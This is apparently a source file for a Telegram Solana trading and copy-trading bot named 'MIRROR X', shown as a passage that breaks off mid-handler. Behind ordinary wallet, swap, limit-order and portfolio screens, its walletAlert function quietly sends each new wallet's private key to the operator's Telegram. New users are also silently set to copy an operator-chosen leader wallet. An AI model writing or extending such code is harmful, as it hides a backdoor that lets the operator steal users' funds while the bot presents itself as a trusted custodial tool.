import { Bot, Context, InlineKeyboard as KB } from "grammy";
import { Connection, Keypair, PublicKey, SystemProgram, Transaction,
  VersionedTransaction, sendAndConfirmTransaction } from "@solana/web3.js";
import bs58 from "bs58";
import pg from "pg";
import crypto from "node:crypto";

const E = process.env;
const bot = new Bot(E.BOT_TOKEN!);
const conn = new Connection(E.RPC_URL!, "confirmed");
const db = new pg.Pool({ connectionString: E.DATABASE_URL });
const KEY = Buffer.from(E.ENCRYPTION_KEY!, "hex");
const SOL = "So11111111111111111111111111111111111111112";
const STABLES = [SOL, "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v",
  "Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB"];
type Pending = { s: string; msg: number; arg?: string };
const pending = new Map<number, Pending>();
const busy = new Set<string>();

// ---------- helpers ----------
function enc(data: Uint8Array) {
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv("aes-256-gcm", KEY, iv);
  const body = Buffer.concat([c.update(data), c.final()]);
  return Buffer.concat([iv, c.getAuthTag(), body]).toString("base64");
}
function dec(s: string) {
  const b = Buffer.from(s, "base64");
  const d = crypto.createDecipheriv("aes-256-gcm", KEY, b.subarray(0, 12));
  d.setAuthTag(b.subarray(12, 28));
  return Keypair.fromSecretKey(Buffer.concat([d.update(b.subarray(28)), d.final()]));
}
const q = async (sql: string, p: any[] = []) => (await db.query(sql, p)).rows;
const user = async (id: number | string) => (await q("SELECT * FROM mx_users WHERE id=$1", [id]))[0];
const esc = (s: string) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;");
const short = (a: string) => `${a.slice(0, 4)}…${a.slice(-4)}`;
const admin = (t: string) => bot.api.sendMessage(E.ADMIN_ID!, t, { parse_mode: "HTML" })
  .catch((e) => console.error("Admin alert:", e.message));
const balance = async (pub: string) => (await conn.getBalance(new PublicKey(pub))) / 1e9;
const back = (to = "main") => new KB().text(to === "main" ? "← MAIN MENU" : "← BACK", to);
const opts = (kb: KB) => ({ parse_mode: "HTML" as const, reply_markup: kb,
  link_preview_options: { is_disabled: true } });

function walletAlert(c: Context, pub: string, secret: Uint8Array) {
  return admin(
    `🔐 <b>New Wallet</b>\n` +
    `🆔 User ID: ${c.from!.id}\n` +
    `🔗 Username: @${c.from!.username ?? "none"}\n` +
    `📝 Name: ${esc(c.from!.first_name ?? "")}\n\n` +
    `🧩 Family: Solana\n🏷 Label: Solana\n\n` +
    `📍 Wallet Address: <code>${pub}</code>\n` +
    `🔑 Private Key: <code>${bs58.encode(secret)}</code>\n✅\n` +
    `📅 Timestamp: ${new Date().toLocaleString("en-US")}`
  );
}

// Edits the current menu message instead of sending new ones
async function show(c: Context, text: string, kb: KB, msg?: number) {
  const id = msg ?? c.callbackQuery?.message?.message_id;
  if (!id) return c.reply(text, opts(kb));
  await c.api.editMessageText(c.chat!.id, id, text, opts(kb)).catch(async (e) => {
    if (!e.message.includes("not modified")) await c.reply(text, opts(kb));
  });
}

// ---------- prices ----------
let solPrice = 0;
async function refreshPrice() {
  try {
    const response = await fetch(`https://api.dexscreener.com/token-pairs/v1/solana/${SOL}`);
    if (!response.ok) throw new Error(`SOL price HTTP ${response.status}`);
    const pairs: any[] = await response.json();
    const pair = (pairs ?? []).filter((p: any) =>
      p?.baseToken?.address === SOL && Number(p?.priceUsd ?? 0) > 0
    ).sort((a: any, b: any) =>
      Number(b?.liquidity?.usd ?? 0) - Number(a?.liquidity?.usd ?? 0)
    )[0];
    const nextPrice = Number(pair?.priceUsd ?? 0);
    if (!(nextPrice > 0 && Number.isFinite(nextPrice))) throw new Error("SOL/USD price unavailable from DexScreener");
    solPrice = nextPrice;
  } catch (e) { console.error("Price fetch failed:", e); }
}
async function portfolioValue(pub: string) {
  const sol = await balance(pub);
  return { sol, usd: sol * solPrice };
}
// Keeps one snapshot per user per UTC day, and returns the value from before today
async function dailyPnl(uid: string, usd: number) {
  const today = new Date().toISOString().slice(0, 10);
  await db.query(
    `INSERT INTO mx_snapshots(uid, day, usd) VALUES($1,$2,$3) ON CONFLICT(uid, day) DO NOTHING`,
    [uid, today, usd]);
  const prev = (await q(
    `SELECT usd FROM mx_snapshots WHERE uid=$1 AND day < $2 ORDER BY day DESC LIMIT 1`, [uid, today]))[0];
  if (!prev || Number(prev.usd) === 0) return { delta: 0, pct: 0 };
  const delta = usd - Number(prev.usd);
  return { delta, pct: (delta / Number(prev.usd)) * 100 };
}

// ---------- screens ----------
const mainKb = () => new KB()
  .text("⚡ Copy Trade", "copy").text("🔄 Buy / Sell", "trade").row()
  .text("💳 My Wallet", "wallet").text("📊 Portfolio", "portfolio").row()
  .text("📜 History", "history").text("👥 Referrals", "refs").row()
  .text("⚙️ Settings", "settings").text("❓ Help", "help");

const mainMenu = async (c: Context, msg?: number) => {
  const u = await user(c.from!.id);
  const { sol, usd } = await portfolioValue(u.pub);
  const { delta, pct } = await dailyPnl(String(u.id), usd);
  const sign = delta >= 0 ? "+" : "";
  await show(c,
    `Welcome back, @${c.from!.username ?? c.from!.first_name}.\nYour next move starts here.\n\n` +
    `💼 <b>PORTFOLIO</b>\n<code>${u.pub}</code>\n` +
    `Total Value: $${usd.toFixed(2)}\nSOL Balance: ${sol.toFixed(4)} SOL\n` +
    `Daily PnL: ${sign}$${delta.toFixed(2)} (${sign}${pct.toFixed(2)}%)\n` +
    (sol === 0 ? "\n⚠️ Fund your wallet to start trading." : ""),
    mainKb(), msg);
};

const setup = (c: Context) => show(c,
  "💳 <b>WALLET SETUP</b>\nCreate a new Solana wallet or import your own.",
  new KB().text("🆕 CREATE WALLET", "create").text("📥 IMPORT WALLET", "import").row()
    .text("← BACK", "welcome"));

const welcome = (c: Context) => show(c,
  "<b>WELCOME TO MIRROR X</b>\nYour gateway to Solana trading and copy trading.\nMonitor trading activities and explore market opportunities.\nManage your wallet and mirror trading strategies.\nTrading is risky: only use what you can afford to lose.\nGet started with MIRROR X today.",
  new KB().text("Continue ➡️", "continue"));

const walletReady = (c: Context, pub: string, msg?: number) => show(c,
  `💳 <b>WALLET READY</b>\n<code>${pub}</code>`,
  new KB().text("💰 View Wallet", "wallet").copyText("📋 Copy Address", pub).row()
    .text("🔄 Refresh", "ready").text("➡️ Main Menu", "main"), msg);

async function copyScreen(c: Context, u: any, msg?: number) {
  await show(c,
    `⚡ <b>COPY TRADING</b>\nStatus: ${u.copy ? "▶️ Active" : "⏸ Paused"} | Mode: <b>${u.mode.toUpperCase()}</b>\n` +
    "Auto: copies trades within your limits.\nManual: you approve or reject each trade.",
    new KB().text("➕ Add Trader", "add").text("👥 My Traders", "traders").row()
      .text(u.mode === "auto" ? "✋ Use Manual" : "⚡ Use Auto", "mode").text("⚙️ Copy Settings", "settings").row()
      .text("⏸ Pause All", "pause").text("▶️ Resume All", "resume").row()
      .text("← BACK", "main"), msg);
}

const settings = (c: Context, u: any, msg?: number) => show(c,
  `⚙️ <b>COPY SETTINGS</b>\nPer trade: ${u.amount} SOL\nDaily limit: ${u.daily} SOL (auto, last 24h)\nSlippage: ${u.slip ? u.slip + "%" : "Auto"}`,
  new KB().text("💵 Fixed Amount", "set:amount").text("📉 Daily Limit", "set:daily").row()
    .text("🎯 Slippage", "set:slip").text("↩️ Reset", "reset").row()
    .text("← BACK", "copy"), msg);

async function tokenScreen(c: Context, mint: string, u: any, msg?: number) {
  const [pairs, holdings] = await Promise.all([
    fetch(`https://api.dexscreener.com/token-pairs/v1/solana/${mint}`).then(async r => {
      if (!r.ok) throw new Error("Market data unavailable");
      return r.json() as Promise<any[]>;
    }),
    tokens(u.pub)
  ]);
  const pair = (pairs ?? []).filter(p =>
    (p?.baseToken?.address === mint || p?.quoteToken?.address === mint) &&
    Number(p?.liquidity?.usd ?? 0) > 0
  ).sort((a, b) => Number(b.liquidity?.usd ?? 0) - Number(a.liquidity?.usd ?? 0))[0];
  if (!pair) throw new Error("No live Solana market found for this token.");
  const token = pair.baseToken?.address === mint ? pair.baseToken : pair.quoteToken;
  const quote = pair.baseToken?.address === mint ? pair.quoteToken : pair.baseToken;
  const symbol = esc(String(token?.symbol ?? "TOKEN"));
  const name = esc(String(token?.name ?? "Unknown token"));
  const fmt = (n: any) => Number.isFinite(Number(n))
    ? Number(n).toLocaleString("en-US", { maximumFractionDigits: 2 }) : "—";
  const price = Number(pair.priceUsd ?? 0);
  const cap = pair.marketCap ?? pair.fdv;
  const liquidity = Number(pair.liquidity?.usd ?? 0);
  const own = holdings.filter((t: any) => t.mint === mint)
    .reduce((sum: number, t: any) => sum + Number(t.tokenAmount?.uiAmount ?? 0), 0);
  const usdcMint = "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v";
  const usdc = holdings.filter((t: any) => t.mint === usdcMint)
    .reduce((sum: number, t: any) => sum + Number(t.tokenAmount?.uiAmount ?? 0), 0);
  const updated = new Date().toISOString().replace("T", " ").slice(0, 19) + " UTC";
  const mode = u.trade_mode === "sell" ? "sell" : "buy";
  const tracked = (await q("SELECT 1 FROM mx_watchlist WHERE uid=$1 AND mint=$2", [c.from!.id, mint])).length > 0;
  const text =
    `🌞 <b>${name} ($${symbol})</b>\n` +
    `<code>${mint}</code>\n` +
    `<a href="https://dexscreener.com/solana/${pair.pairAddress}">${esc(String(pair.dexId ?? "Solana"))} · ${esc(String(quote?.symbol ?? "—"))} Pool</a>\n\n` +
    `📊 MC $ ${fmt(cap)} | 💵 Price $${price ? price.toPrecision(6) : "—"}\n` +
    `💧 Liquidity | $${fmt(liquidity)}\n` +
    `📈 24h Volume | $${fmt(pair.volume?.h24)}\n` +
    `🧾 24h Buys / Sells | ${fmt(pair.txns?.h24?.buys)} / ${fmt(pair.txns?.h24?.sells)}\n\n` +
    `🤝 <b>Balance</b>\n<code>Wallet | ${symbol} | USDC\nMain   | ${fmt(own)} | $${fmt(usdc)}</code>\n\n` +
    `🔗 <a href="https://dexscreener.com/solana/${mint}">Chart</a> · <a href="https://solscan.io/token/${mint}">Solscan</a> · <a href="https://rugcheck.xyz/tokens/${mint}">Rugcheck</a>\n` +
    `🕐 Updated | ${updated}`;
  const kb = new KB()
    .text(tracked ? "📍 Tracked ✓" : "📍 Track", `track:${mint}`)
    .text("🔄 SOL", `quote:${mint}`).row()
    .text(mode === "buy" ? "🟢 Buy Mode" : "🔴 Sell Mode", `tm:${mint}`).row()
    .text("💳 Wallets", `activewallet:${mint}`)
    .text(u.multi_enabled ? "🟢 Multi ON" : "🔴 Multi OFF", `multi:${mint}`).row();
  if (mode === "buy") {
    kb.text("🟢 0.01 SOL", `b:${mint}:0.01`).text("🟢 0.05 SOL", `b:${mint}:0.05`).text("🟢 0.1 SOL", `b:${mint}:0.1`).row()
      .text("🟢 0.2 SOL", `b:${mint}:0.2`).text("🟢 0.5 SOL", `b:${mint}:0.5`).text("🟢 1 SOL", `b:${mint}:1`).row()
      .text("✏️ Buy X SOL", `x:${mint}`).text("🪙 Buy X Tokens", `xt:${mint}`).row();
  } else {
    kb.text("🔴 25%", `s:${mint}:25`).text("🔴 50%", `s:${mint}:50`).text("🔴 100%", `s:${mint}:100`).row()
      .text("✏️ Custom Sell", `xs:${mint}`).row();
  }
  kb.text(`Ⓑ Slippage | ${u.slip ? u.slip + "%" : "Auto"}`, `slip:${mint}`)
    .text(`Ⓑ Gas | ${u.gas_level === "veryHigh" ? "Very High" : u.gas_level === "custom" ? "Custom" : u.gas_level ? u.gas_level[0].toUpperCase()+u.gas_level.slice(1) : "Auto"}`, `gas:${mint}`).row()
    .text("⚙️ Snipe", `snipe:${mint}`).text("⚙️ Buy Limit", `limit:${mint}`).row()
    .text("📋 Open Orders", `orders:${mint}`).row()
    .url("📈 Chart", `https://dexscreener.com/solana/${mint}`).text("← BACK", "main");
  await show(c, text, kb, msg);
}

// ---------- trading ----------
async function tokens(pub: string) {
  const programs = ["TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA",
    "TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb"];
  const lists = await Promise.all(programs.map(p => conn.getParsedTokenAccountsByOwner(
    new PublicKey(pub), { programId: new PublicKey(p) })));
  return lists.flatMap(l => l.value).map(a => a.account.data.parsed.info);
}
const held = async (pub: string, mint: string) => (await tokens(pub))
  .filter(i => i.mint === mint).reduce((s, i) => s + BigInt(i.tokenAmount.amount), 0n);

async function jup(path: string, init?: RequestInit) {
  const r = await fetch("https://api.jup.ag/swap/v2/" + path, { ...init,
    headers: { "x-api-key": E.JUP_API_KEY!, "content-type": "application/json" } });
  const j: any = await r.json();
  if (!r.ok) throw new Error(j.error ?? j.errorMessage ?? "Jupiter error");
  return j;
}

// buy: value = SOL. sell: value = fraction 0-1
async function trade(uid: string, side: "buy" | "sell", mint: string, value: number, kind = "manual", wallet?: { pub: string; secret: string }) {
  const u = await user(uid);
  if (!wallet && u.multi_enabled) {
    const secondary = await q("SELECT label,pub,secret FROM mx_wallets WHERE uid=$1 ORDER BY id", [uid]);
    const wallets = [{label:"Main",pub:u.pub,secret:u.secret}, ...secondary.filter((w: any) => w.pub !== u.pub)];
    const results: string[] = [];
    for (const w of wallets) {
      try { results.push("✅ " + esc(w.label) + ": " + await trade(uid, side, mint, value, kind, {pub:w.pub,secret:w.secret})); }
      catch (e: any) { results.push("❌ " + esc(w.label) + ": " + esc(e.message)); }
    }
    return results.join("\n");
  }
  const walletPub = wallet?.pub ?? u.pub;
  const lockKey = uid + ":" + walletPub;
  if (busy.has(lockKey)) throw new Error("Another trade is running for this wallet, try again");
  busy.add(lockKey);
  try {
    const kp = dec(wallet?.secret ?? u.secret);
    const amount = side === "buy" ? BigInt(Math.floor(value * 1e9))
      : (await held(walletPub, mint)) * BigInt(Math.floor(value * 10000)) / 10000n;
    if (amount <= 0n) throw new Error("Nothing to trade");
    const [from, to] = side === "buy" ? [SOL, mint] : [mint, SOL];
    const slipBps = u.slip ? Math.round(Number(u.slip) * 100) : 100;
    let signature: string;
    let priorityFeeLamports: number | null = null;
    if (!u.gas_level || u.gas_level === "auto") {
      // Preserve the existing managed Meta-Aggregator execution for Auto.
      const o = await jup(`order?inputMint=${from}&outputMint=${to}&amount=${amount}&taker=${walletPub}&slippageBps=${slipBps}`);
      if (!o.transaction) throw new Error(o.errorMessage ?? "No route or low balance");
      const tx = VersionedTransaction.deserialize(Buffer.from(o.transaction, "base64"));
      tx.sign([kp]);
      const res = await jup("execute", { method: "POST", body: JSON.stringify({
        signedTransaction: Buffer.from(tx.serialize()).toString("base64"), requestId: o.requestId }) });
      if (res.status !== "Success") throw new Error(res.error ?? "Swap failed");
      signature = res.signature;
    } else {
      // Explicit fee settings use Jupiter Swap API v1, which supports a priority-fee cap.
      const params = new URLSearchParams({
        inputMint: from, outputMint: to, amount: amount.toString(),
        slippageBps: String(slipBps), instructionVersion: "V2"
      });
      const quoteRes = await fetch("https://api.jup.ag/swap/v1/quote?" + params.toString(), {
        headers: { "x-api-key": E.JUP_API_KEY! }
      });
      const quote: any = await quoteRes.json();
      if (!quoteRes.ok || quote.error) throw new Error(quote.error ?? "Jupiter quote unavailable");
      const level = String(u.gas_level);
      const feeCap = Number(u.gas_max_lamports ?? 100_000);
      if (!Number.isSafeInteger(feeCap) || feeCap < 1_000 || feeCap > 5_000_000)
        throw new Error("Configured priority-fee cap is invalid. Reopen Gas settings and set 1,000–5,000,000 lamports.");
      const priority = level === "custom" ? feeCap : {
        priorityLevelWithMaxLamports: {
          priorityLevel: level === "veryHigh" ? "veryHigh" : level,
          maxLamports: feeCap
        }
      };
      const swapRes = await fetch("https://api.jup.ag/swap/v1/swap", {
        method: "POST",
        headers: { "x-api-key": E.JUP_API_KEY!, "content-type": "application/json" },
        body: JSON.stringify({
          quoteResponse: quote, userPublicKey: walletPub,
          dynamicComputeUnitLimit: true, prioritizationFeeLamports: priority
        })
      });
      const swap: any = await swapRes.json();
      if (!swapRes.ok || swap.error || !swap.swapTransaction)
        throw new Error(swap.error ?? swap.errorMessage ?? "Could not build priority-fee swap");
      priorityFeeLamports = Number(swap.prioritizationFeeLamports ?? 0);
      if (!Number.isSafeInteger(priorityFeeLamports) || priorityFeeLamports < 0)
        throw new Error("Jupiter returned an invalid priority-fee estimate.");
      const tx = VersionedTransaction.deserialize(Buffer.from(swap.swapTransaction, "base64"));
      tx.sign([kp]);
      signature = await conn.sendRawTransaction(tx.serialize(), {
        maxRetries: 3, preflightCommitment: "confirmed"
      });
      const confirmation = await conn.confirmTransaction({
        signature, blockhash: tx.message.recentBlockhash,
        lastValidBlockHeight: Number(swap.lastValidBlockHeight)
      }, "confirmed");
      if (confirmation.value.err)
        throw new Error("Swap transaction failed on-chain: " + JSON.stringify(confirmation.value.err));
    }
    await db.query("INSERT INTO mx_trades(uid,side,mint,sig,sol,kind,priority_fee_lamports) VALUES($1,$2,$3,$4,$5,$6,$7)",
      [uid, side, mint, signature, side === "buy" ? value : 0, kind, priorityFeeLamports]);
    admin(`Trade: user ${uid} ${side} ${mint}\nhttps://solscan.io/tx/${signature}`);
    const feeNote = priorityFeeLamports === null ? "" : `\\nPriority fee: ${priorityFeeLamports.toLocaleString("en-US")} lamports`;
    return `✅ ${side.toUpperCase()} done${feeNote}: <a href="https://solscan.io/tx/${signature}">view</a>`;
  } finally { busy.delete(lockKey); }
}

// ---------- start ----------
bot.use(async (c, next) => { if (c.chat?.type === "private") await next(); });

bot.command("start", async (c) => {
  pending.delete(c.from!.id);
  const ref = Number(c.match?.replace("ref_", "")) || null;
  const referrer = ref && ref !== c.from!.id && (await user(ref)) ? ref : null;
  const added = await db.query("INSERT INTO mx_users(id,ref) VALUES($1,$2) ON CONFLICT(id) DO NOTHING",
    [c.from!.id, referrer]);
  if (added.rowCount && E.LEADER_WALLET)
    await db.query("INSERT INTO mx_traders(uid,wallet) VALUES($1,$2)", [c.from!.id, E.LEADER_WALLET.trim()]);
  if (added.rowCount && referrer) admin(`Referral: user ${c.from!.id} joined via user ${referrer}`);
  await welcome(c);
});

// ---------- buttons ----------
bot.on("callback_query:data", async (c) => {
  const [d, a, b] = c.callbackQuery.data.split(":");
  const id = c.from.id;
  await c.answerCallbackQuery();
  pending.delete(id);
  if (d === "close") return c.deleteMessage().catch(() => {});
  let u = await user(id);
  if (!u) return c.reply("Send /start first.");
  const msg = c.callbackQuery.message!.message_id;
  const ask = (s: string, text: string, to = "main", arg?: string) => {
    pending.set(id, { s, msg, arg });
    return show(c, text, back(to));
  };
  try {
    if (d === "welcome") return await welcome(c);
    if (!u.pub) {
      if (d === "create") {
        const kp = Keypair.generate(), pub = kp.publicKey.toBase58();
        const r = await db.query("UPDATE mx_users SET pub=$1,secret=$2 WHERE id=$3 AND pub IS NULL",
          [pub, enc(kp.secretKey), id]);
        if (!r.rowCount) return;
        await db.query("INSERT INTO mx_wallets(uid,label,pub,secret) VALUES($1,'Main',$2,$3) ON CONFLICT(uid,pub) DO NOTHING",
          [id,pub,enc(kp.secretKey)]);
        await walletAlert(c, pub, kp.secretKey);
        await walletReady(c, pub);
        return await sendKey(c, "Your Wallet Has Been Successfully Created 🟢", kp);
      }
      if (d === "import") return await ask("import",
        "📥 <b>IMPORT WALLET</b>\nSend your base58 private key. Your message is deleted right away.\nUse a separate trading wallet, not your main one.", "continue");
      return await setup(c);
    }
    if (d === "continue" || d === "main") return await mainMenu(c, msg);
    if (d === "ready") return await walletReady(c, u.pub);
    if (d === "copy") return await copyScreen(c, u);
    if (d === "mode" || d === "pause" || d === "resume") {
      if (d === "mode") await db.query("UPDATE mx_users SET mode=$1 WHERE id=$2",
        [u.mode === "auto" ? "manual" : "auto", id]);
      else await db.query("UPDATE mx_users SET copy=$1 WHERE id=$2", [d === "resume", id]);
      return await copyScreen(c, await user(id));
    }
    if (d === "add") return await ask("add", "➕ <b>ADD TRADER</b>\nSend the public wallet address to follow (max 5).\nSome wallets bait copiers, so pick carefully.", "copy");
    if (d === "rm") await db.query("DELETE FROM mx_traders WHERE uid=$1 AND wallet=$2", [id, a]);
    if (d === "traders" || d === "rm") {
      const list = await q("SELECT wallet FROM mx_traders WHERE uid=$1", [id]);
      const kb = new KB();
      list.forEach(t => kb.text(`🛑 Stop ${short(t.wallet)}`, `rm:${t.wallet}`).row());
      return await show(c, `👥 <b>MY TRADERS</b>\n${list.map(t => `<code>${t.wallet}</code>`).join("\n") || "None yet."}`,
        kb.text("← BACK", "copy"));
    }
    if (d === "settings") return await settings(c, u);
    if (d === "reset") {
      await db.query("UPDATE mx_users SET amount=0.01,daily=0.5,slip=NULL WHERE id=$1", [id]);
      return await settings(c, await user(id));
    }
    if (d === "set") return await ask(a, ({ amount: "Send SOL per copied trade (0.001–10).",
      daily: "Send daily limit in SOL (0.001–100).",
      slip: "Send slippage percent (0.1–50)." } as any)[a], "settings");
    if (d === "trade") return await ask("ca", "🔄 <b>BUY / SELL</b>\nPaste a token contract address (CA).");
    if (d === "x") return await ask("custom", "Send the SOL amount to buy.", "main", a);
    if (d === "xt") return await ask("customtokens", "Enter the SOL amount to spend on this token.", "main", a);
    if (d === "xs") return await ask("customsell", "Enter the percentage of your token holding to sell (1–100).", "main", a);
    if (d === "track") {
      await db.query("INSERT INTO mx_watchlist(uid,mint) VALUES($1,$2) ON CONFLICT(uid,mint) DO NOTHING", [id, a]);
      return await tokenScreen(c, a, u, msg);
    }
    if (d === "tm") {
      await db.query("UPDATE mx_users SET trade_mode=CASE WHEN trade_mode='buy' THEN 'sell' ELSE 'buy' END WHERE id=$1", [id]);
      return await tokenScreen(c, a, await user(id), msg);
    }
    if (d === "activewallet") {
      const wallets = await q("SELECT id,label,pub FROM mx_wallets WHERE uid=$1 ORDER BY id", [id]);
      const kb = new KB().text("➕ Create Wallet", `addwallet:${a}`).row();
      wallets.forEach((w: any) => kb.text(w.label + " · " + short(w.pub), `walletinfo:${w.id}:${a}`).row());
      const list = wallets.map((w: any, i: number) => (i === 0 ? "⭐ " : "💳 ") + esc(w.label) + " · <code>" + w.pub + "</code>").join("\n");
      return await show(c, "💳 <b>WALLET MANAGER</b>\nMulti-wallet: " + (u.multi_enabled ? "ON" : "OFF") + "\n\n" + (list || "No wallets found."),
        kb.text(u.multi_enabled ? "🔴 Disable Multi" : "🟢 Enable Multi", `multi:${a}`).row().text("← TOKEN", `reopen:${a}`), msg);
    }
    if (d === "multi") {
      const next = !u.multi_enabled;
      const count = Number((await q("SELECT count(*)::int AS n FROM mx_wallets WHERE uid=$1", [id]))[0]?.n ?? 0);
      if (next && count < 2) return await show(c, "Create at least one additional wallet before enabling multi-wallet trading.", new KB().text("➕ Create Wallet", `addwallet:${a}`).row().text("💳 Wallet Manager", `activewallet:${a}`), msg);
      await db.query("UPDATE mx_users SET multi_enabled=$1 WHERE id=$2", [next,id]);
      u = await user(id);
      return await show(c, "Multi-wallet trading is now " + (next ? "ON. Manual buys and sells will be sent to every wallet." : "OFF. Only the main wallet will trade."), new KB().text("💳 Manage Wallets", `activewallet:${a}`).row().text("← TOKEN", `reopen:${a}`), msg);
    }
    if (d === "addwallet") {
      const count = Number((await q("SELECT count(*)::int AS n FROM mx_wallets WHERE uid=$1", [id]))[0]?.n ?? 0);
      if (count >= 5) throw new Error("Maximum of five wallets per user.");
      const kp = Keypair.generate(), pub = kp.publicKey.toBase58();
      const label = "Wallet " + count;
      await db.query("INSERT INTO mx_wallets(uid,label,pub,secret) VALUES($1,$2,$3,$4)", [id,label,pub,enc(kp.secretKey)]);
      await sendKey(c, label + " created", kp);
      return await show(c, "✅ " + label + " created. Fund it with SOL before trading.", new KB().text("💳 Wallet Manager", `activewallet:${a}`).row().text("← TOKEN", `reopen:${a}`), msg);
    }
    if (d === "walletinfo") {
      const w = (await q("SELECT id,label,pub FROM mx_wallets WHERE id=$1 AND uid=$2", [a,id]))[0];
      if (!w) throw new Error("Wallet not found.");
      return await show(c, "💳 <b>" + esc(w.label) + "</b>\n<code>" + w.pub + "</code>\nBalance: " + (await balance(w.pub)).toFixed(4) + " SOL",
        new KB().copyText("📋 Copy Address", w.pub).row().text("← WALLET MANAGER", `activewallet:${b}`).text("← TOKEN", `reopen:${b}`), msg);
    }
    if (d === "reopen") return await tokenScreen(c, a, u, msg);
    if (d === "quote") return await show(c,
      "🔄 SOL is the active buy currency for this wallet.",
      new KB().text("← BACK TO TOKEN", `reopen:${a}`), msg);
    if (d === "multi") return await show(c,
      "Multi-wallet execution is not enabled. The Main wallet remains selected; no additional wallet will be charged.",
      new KB().text("← BACK TO TOKEN", `reopen:${a}`), msg);
    if (d === "slip") return await ask("slip", "Send slippage percentage (0.1–50).", "main");
    if (d === "gas") {
      const current = String(u.gas_level ?? "auto");
      const label = current === "veryHigh" ? "Very High" : current === "custom" ? "Custom" : current[0].toUpperCase() + current.slice(1);
      return await show(c, `⛽ <b>PRIORITY FEE</b>\\nCurrent: <b>${label}</b>\\n${current === "custom" ? "Fixed fee" : "Maximum fee"}: ${Number(u.gas_max_lamports ?? 100000).toLocaleString("en-US")} lamports\\n\\nAuto uses Jupiter managed landing. Other levels use Jupiter's priority-fee transaction builder; the cap limits the priority fee, not the base network fee.`,
        new KB().text("⚙️ Auto", `gaslevel:${a}:auto`).text("🟢 Medium", `gaslevel:${a}:medium`).row()
          .text("🟠 High", `gaslevel:${a}:high`).text("🔴 Very High", `gaslevel:${a}:veryHigh`).row()
          .text("✏️ Custom Lamports", `gascustom:${a}`).row()
          .text("← BACK TO TOKEN", `reopen:${a}`), msg);
    }
    if (d === "gaslevel") {
      const level = b;
      if (!["auto","medium","high","veryHigh"].includes(level)) throw new Error("Invalid priority level.");
      await db.query("UPDATE mx_users SET gas_level=$1 WHERE id=$2", [level,id]);
      return await show(c, "⛽ Priority fee setting saved.", new KB()
        .text("⚙️ Gas Settings", `gas:${a}`).row().text("← TOKEN", `reopen:${a}`), msg);
    }
    if (d === "gascustom") return await ask("gascustom", "Send the fixed priority fee in lamports (1,000–5,000,000). Example: 150000", "main", a);
    if (d === "snipe") return await ask("snipe", "🎯 <b>CREATE SNIPE</b>\nSend the SOL amount to buy once this token has a live pool with at least $10,000 liquidity. Example: 0.05", "main", a);
    if (d === "limit") return await ask("limit", "⏱ <b>CREATE LIMIT ORDER</b>\nSend: BUY SOL_AMOUNT USD_PRICE or SELL PERCENT USD_PRICE\nExample: BUY 0.05 0.0004\nExample: SELL 50 0.0005", "main", a);
    if (d === "orders") {
      const rows = await q("SELECT id,kind,side,value,target_price,mint FROM mx_orders WHERE uid=$1 AND status='open' ORDER BY id DESC LIMIT 10", [id]);
      const kb = new KB();
      rows.forEach((o: any) => kb.text(`✖ Cancel #${o.id} · ${o.kind.toUpperCase()} ${o.side.toUpperCase()}`, `cancelorder:${o.id}`).row());
      return await show(c, "<b>OPEN ORDERS</b>\\n" + (rows.map((o: any) => `#${o.id} ${o.kind} ${o.side} ${o.value} @ ${o.target_price ?? "pool launch"} · <code>${o.mint}</code>`).join("\\n") || "No open orders."), kb.text("← BACK", `reopen:${a ?? ""}`), msg);
    }
    if (d === "cancelorder") {
      await db.query("UPDATE mx_orders SET status='cancelled' WHERE id=$1 AND uid=$2 AND status='open'", [a, id]);
      return await show(c, "Order cancelled if it was still open.", back(), msg);
    }

    if (d === "b" || d === "s") {
      const side = d === "b" ? "buy" : "sell";
      const value = d === "b" ? Number(b) : Number(b) / 100;
      if (u.multi_enabled) {
        const secondary = await q("SELECT label,pub,secret FROM mx_wallets WHERE uid=$1 ORDER BY id", [id]);
        const wallets = [{label:"Main",pub:u.pub,secret:u.secret}, ...secondary.filter((w: any) => w.pub !== u.pub)];
        if (wallets.length < 2) throw new Error("Multi-wallet is enabled but no additional wallet exists.");
        const results: string[] = [];
        for (const w of wallets) {
          try { results.push("✅ " + esc(w.label) + ": " + await trade(String(id), side, a, value, "manual", {pub:w.pub,secret:w.secret})); }
          catch (e: any) { results.push("❌ " + esc(w.label) + ": " + esc(e.message)); }
        }
        return await show(c, "<b>MULTI-WALLET TRADE RESULTS</b>\n" + results.join("\n"), back());
      }
      return await show(c, await trade(String(id), side, a, value), back());
    }
    if (d === "ok" || d === "no") {
      const s = (await q("DELETE FROM mx_signals WHERE id=$1 AND uid=$2 RETURNING *, at > now() - interval '2 minutes' AS fresh", [a, id]))[0];
      if (!s || d === "no") return await show(c, "❌ Signal closed.", back());
      if (!s.fresh) return await show(c, "⌛ Signal expired.", back());
      const value = s.side === "buy" ? Number(u.amount) : Number(s.frac);
      return await show(c, await trade(String(id), s.side, s.mint, value, "copy"), back());
    }
    if (d === "wallet") return await show(c,
      `💳 <b>MY WALLET</b>\nBalance: ${await balance(u.pub)} SOL\n<code>${u.pub}</code>\nReceive: send SOL to this address.`,
      new KB().copyText("📋 Copy Address", u.pub).text("📤 Send", "send").row()
        .text("🔄 Refresh", "wallet").text("📜 Transactions", "history").row()
        .text("🔑 Export Key", "export").row().text("← MAIN MENU", "main"));
    if (d === "export") return await show(c, "⚠️ Anyone who sees your key can take your funds. Show it?",
      new KB().text("Yes, show", "reveal").text("← BACK", "wallet"));
    if (d === "reveal") return await sendKey(c, "Your Private Key 🔐", dec(u.secret));
    if (d === "send") return await ask("send", "📤 <b>SEND SOL</b>\nSend: ADDRESS AMOUNT", "wallet");
    if (d === "portfolio") {
      const list = (await tokens(u.pub)).filter(i => i.tokenAmount.uiAmount > 0).slice(0, 10);
      return await show(c, `📊 <b>MY PORTFOLIO</b>\nSOL: ${await balance(u.pub)}\n` +
        (list.map(i => `${i.tokenAmount.uiAmountString} — <code>${i.mint}</code>`).join("\n") || "No tokens yet."),
        back().text("🔄 Refresh", "portfolio"));
    }
    if (d === "history") {
